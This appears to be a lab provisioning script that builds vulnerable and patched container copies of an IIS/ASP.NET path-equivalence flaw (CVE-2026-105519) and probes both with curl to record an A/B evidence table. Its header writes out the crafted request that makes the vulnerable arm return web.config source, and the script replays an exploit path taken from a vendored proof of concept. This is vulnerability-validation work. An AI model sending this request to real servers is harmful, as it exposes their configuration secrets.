#!/usr/bin/env bash
# Build and start both CVE-2026-105519 victims, then print the answers that are the claim.
#
#   ff-iis-105519-vuln     :8134  IIS 10.0 / ASP.NET 4.8 before KB5143584 (Windows Server 2022
#                                 build 20348.6016): the crafted request
#                                 `GET /(X(A))/web.config.js/ssssss/..?\..\?rid=<nonce>` answers 200
#                                 with the *source* of web.config - the file a 302 to the login page
#                                 would otherwise have protected (the disclosure the CVE is about)
#   ff-iis-105519-patched  :8135  the same site with the fixed resolver (build 20348.6019): the same
#                                 request answers 404, and `GET /web.config` is still the same 302
#                                 login redirect, which is what shows the fix removed the path
#                                 equivalence and not the authentication
#
# One Containerfile and one build arg, so the twins differ by the one `resolve_mode` field in their arm
# spec and nothing else (lab/apps/php.md: the control arm is required evidence, not an optional
# extra). The site - routes, file bytes, both answer tables - comes from
# controller/signatures/signatures.yaml through build-vhost.py and is never copied by hand, and
# `build-vhost.py --check` runs here so a stale committed app/ fails the provision instead of silently
# producing an A/B that measured a different site (lab/iis-145705's and lab/dotnet-142748's
# provision.sh, same gate).
#
# Usage:
#   ./provision.sh                      # regenerate, build both arms, run both containers
#   ./provision.sh --build-only         # build the images, do not (re)start the containers
#   SSH=operator@10.20.0.226 ./provision.sh   # the default: build and run with podman there
#   SSH= RUNTIME=docker ./provision.sh  # build and run on the machine you are on
#
# The default host is ff-apache02 (10.20.0.226), the victim host lab/manifest.json allocates ports
# from; 8134/8135 are this CVE's pair (8130/8131 are CVE-2026-145705, 8132/8133 CVE-2026-147577,
# 8128/8129 CVE-2026-0342, 8126/8127 CVE-2026-145717). Provisioning there is what makes the rows this
# branch adds true.
set -euo pipefail
cd "$(dirname "$0")"

VULN_PORT=${VULN_PORT:-8134}
PATCHED_PORT=${PATCHED_PORT:-8135}
IMAGE_TAG=${IMAGE_TAG:-1.0.0}
SSH=${SSH-operator@10.20.0.226}
SSH_KEY=${SSH_KEY:-~/.ssh/fleet_dispatch_key}
STAGE=${STAGE:-$PWD/tmp}
BUILD_ONLY=${1:-}
[ -n "${PYTHON:-}" ] || PYTHON=python3
if [ -x <repository>/.venv/bin/python ]; then
    PYTHON=<repository>/.venv/bin/python   # has PyYAML; bare python3 may not
fi

# Every request printed at the end is read back from the store rather than repeated here:
# `--print-exploit` answers with the request line the reference PoC's own `attack_path()` builds for
# the entry's protected file, and `--print-benign` with the site's start page. Same strings as the
# tests, the app's answer table and the A/B replays, so nothing can be probed here that the ledger does
# not declare - and a probe that sent some other spelling would prove nothing about path equivalence
# (142748's friction-97 is the precedent for wiring the probe to the store instead of to a copy).
EXPLOIT=${EXPLOIT_OVERRIDE:-$("$PYTHON" "$PWD/build-vhost.py" --print-exploit)}
BENIGN=${BENIGN_OVERRIDE:-$("$PYTHON" "$PWD/build-vhost.py" --print-benign)}
PROTECTED=/web.config           # the file the disclosure proves the bug reached
[ -n "${PROTECTED_OVERRIDE:-}" ] && PROTECTED=$PROTECTED_OVERRIDE

# ---------------------------------------------------------------------------
# 1. Regenerate the site from the store, then stage the build context.
# ---------------------------------------------------------------------------
"$PYTHON" "$PWD/build-vhost.py"                    # -> app/routes.json, app/files/*, app/arms/*.json
"$PYTHON" "$PWD/build-vhost.py" --check            # and prove the tree matches the store
mkdir -p "$STAGE"
cp "$PWD/Containerfile" "$STAGE/Containerfile"
rm -rf "$STAGE/app"                                # `rm -rf` on a missing path exits 0; a `[ -d ] &&` test would not
cp -r "$PWD/app" "$STAGE/app"                      # the image's whole /app, generated files included
# The vendored upstream PoC belongs in the image too: app/iis_patheq.py imports it for its
# `attack_path`/`machine_key` validators, and `reference_poc.py` lives next to build-vhost.py rather
# than in app/ (app/ is the generated surface and build-vhost.py --check asserts its exact contents).
# So it is copied into the *staged* app/, which is what the Containerfile's
# `app/{iis_patheq.py,reference_poc.py,...}` comment promises - without it the build dies at the
# self-test step with `ModuleNotFoundError: No module named 'reference_poc'` (the failure
# lab/iis-145705/provision.sh records for its own first provision).
cp "$PWD/reference_poc.py" "$STAGE/app/reference_poc.py"

# ---------------------------------------------------------------------------
# 2/3. Build both arms and run both containers, through ssh+podman or locally with $RUNTIME.
# ---------------------------------------------------------------------------
if [ -n "$SSH" ]; then
    REMOTE_STAGE=/tmp/ff-iis-105519-stage
    SSH_CMD=(ssh -i "$SSH_KEY" -o StrictHostKeyChecking=no -o BatchMode=yes "$SSH")
    build() { # <arm>
        echo "building localhost/ff-iis-105519:${IMAGE_TAG}-$1 on $SSH (podman)"
        "${SSH_CMD[@]}" "sudo -n podman build --build-arg ARM=$1 \
            -t localhost/ff-iis-105519:${IMAGE_TAG}-$1 $REMOTE_STAGE" | tail -3
    }
    run() { # <arm> <port>
        echo "starting ff-iis-105519-$1 on ${SSH}:${2}"
        "${SSH_CMD[@]}" "sudo -n podman rm -f ff-iis-105519-$1 >/dev/null 2>&1 || true; \
            sudo -n podman run -d --name ff-iis-105519-$1 -p ${2}:8080 \
            localhost/ff-iis-105519:${IMAGE_TAG}-$1 >/dev/null"
    }
    remote() { # <command run on the host, stdout only>
        "${SSH_CMD[@]}" "$1"
    }
    wait_for() { # <port>
        local port=$1
        for _ in $(seq 1 60); do
            if remote "(ss -ltn || true) | grep -q ':${port} '" 2>/dev/null; then return 0; fi
            sleep 0.5
        done
        echo "nothing listening on ${SSH}:${port}" >&2
        remote "sudo -n podman logs --tail 20 ff-iis-105519-vuln 2>&1 | tail -25" >&2 || true
        return 1
    }
    stage() { # put the build context on the host
        echo "staging $STAGE -> $SSH:$REMOTE_STAGE"
        tar -C "$STAGE" -cf - . | "${SSH_CMD[@]}" \
            "sudo -n rm -rf $REMOTE_STAGE && sudo -n mkdir -p $REMOTE_STAGE && sudo -n tar -C $REMOTE_STAGE -xf -"
    }
else
    RUNTIME=${RUNTIME:-docker}
    build() {
        echo "building localhost/ff-iis-105519:${IMAGE_TAG}-$1 with $RUNTIME"
        "$RUNTIME" build --network host --build-arg "ARM=$1" \
            -t "localhost/ff-iis-105519:${IMAGE_TAG}-$1" -f "$STAGE/Containerfile" "$STAGE"
    }
    run() {
        "$RUNTIME" rm -f "ff-iis-105519-$1" >/dev/null 2>&1 || true
        "$RUNTIME" run -d --name "ff-iis-105519-$1" -p "${2}:8080" \
            "localhost/ff-iis-105519:${IMAGE_TAG}-$1" >/dev/null
    }
    remote() { eval "$1"; }
    wait_for() {
        local port=$1
        for _ in $(seq 1 60); do
            curl -sf -o /dev/null --max-time 2 "http://127.0.0.1:${port}/" && return 0
            sleep 0.5
        done
        echo "nothing listening on 127.0.0.1:${port}" >&2
        "$RUNTIME" logs --tail 20 "ff-iis-105519-$1" >&2 || true
        return 1
    }
    stage() { :; }
fi

# Every path is quoted for the shell that runs it, and `--path-as-is` stops curl rewriting `.`/`..`
# segments out of the URL. For this CVE that flag is not decoration: the exploit request's path ends in
# `/..`, and a curl that normalises it away sends `/ (X(A))/web.config.js`, a *different* request from
# the one the store declares - the same class of mistake lab/dotnet-142748 recorded when its first
# probe normalised the exploit path and the run measured nothing.
CURL="curl -s --path-as-is --max-time 10"
probe() { # <port> <path> -> "<status> <bytes>"
    local port=$1 path=$2
    remote "$CURL -o /dev/null -w '%{http_code} %{size_download}B' 'http://127.0.0.1:${port}${path}'"
}
headers() { # <port> <path> -> the header line(s) that identify the answer
    local port=$1 path=$2
    remote "$CURL -D - -o /dev/null 'http://127.0.0.1:${port}${path}'" | tr -d '\r' \
        | awk '/^HTTP|^Server|^X-AspNet|^Location|^Content-/ {printf "%s ", $0}'
}
fetch() { # <port> <path> -> first 200 bytes of the body
    local port=$1 path=$2
    remote "$CURL 'http://127.0.0.1:${port}${path}'" | head -c 200
}

stage
for arm in vuln patched; do
    build "$arm"
done
[ "$BUILD_ONLY" = "--build-only" ] && exit 0

for arm in vuln patched; do
    [ "$arm" = patched ] && port=$PATCHED_PORT || port=$VULN_PORT
    run "$arm" "$port"
    wait_for "$port"
done

# ---------------------------------------------------------------------------
# 4. The answers, printed so provisioning and the recorded evidence agree. Three pairs, each one a
#    counterfactual the manifest's verdict rests on: the exploit request on both arms (200 with the
#    protected file's source vs 404), the protected file itself on both arms (the same 302 login
#    redirect on both, so the fix cannot be credited with removing authentication), and a plain GET /
#    on both arms (the benign control: an ordinary request still gets the ordinary site, so the rule
#    cannot be credited with breaking the victim).
# ---------------------------------------------------------------------------
echo
printf 'vuln    exploit request  %s   %s\n' "$(probe "$VULN_PORT" "$EXPLOIT")" "$EXPLOIT"
printf '        %s\n' "$(headers "$VULN_PORT" "$EXPLOIT")"
printf '        body: %s\n' "$(fetch "$VULN_PORT" "$EXPLOIT")"
printf 'patched same request     %s   %s\n' "$(probe "$PATCHED_PORT" "$EXPLOIT")" "$EXPLOIT"
printf '        %s\n' "$(headers "$PATCHED_PORT" "$EXPLOIT")"
printf 'vuln    GET %s   %s   (anonymous: the login redirect, not the file)\n' \
    "$PROTECTED" "$(probe "$VULN_PORT" "$PROTECTED")"
printf 'patched GET %s   %s   (authentication unchanged by the fix)\n' \
    "$PROTECTED" "$(probe "$PATCHED_PORT" "$PROTECTED")"
printf 'vuln    GET %s          %s   (benign control)\n' "$BENIGN" "$(probe "$VULN_PORT" "$BENIGN")"
printf 'patched GET %s          %s   (benign control)\n' "$BENIGN" "$(probe "$PATCHED_PORT" "$BENIGN")"

# The image digests, because lab/exploits/CVE-2026-105519/manifest.json records them and a manifest
# that quotes a digest nobody measured is a claim the next session cannot check.
if [ -n "$SSH" ]; then
    for arm in vuln patched; do
        printf 'digest %s %s\n' "$arm" \
            "$(remote "sudo -n podman inspect --format '{{index .RepoDigests 0}}' \
              localhost/ff-iis-105519:${IMAGE_TAG}-${arm} 2>/dev/null || true")"
    done
fi
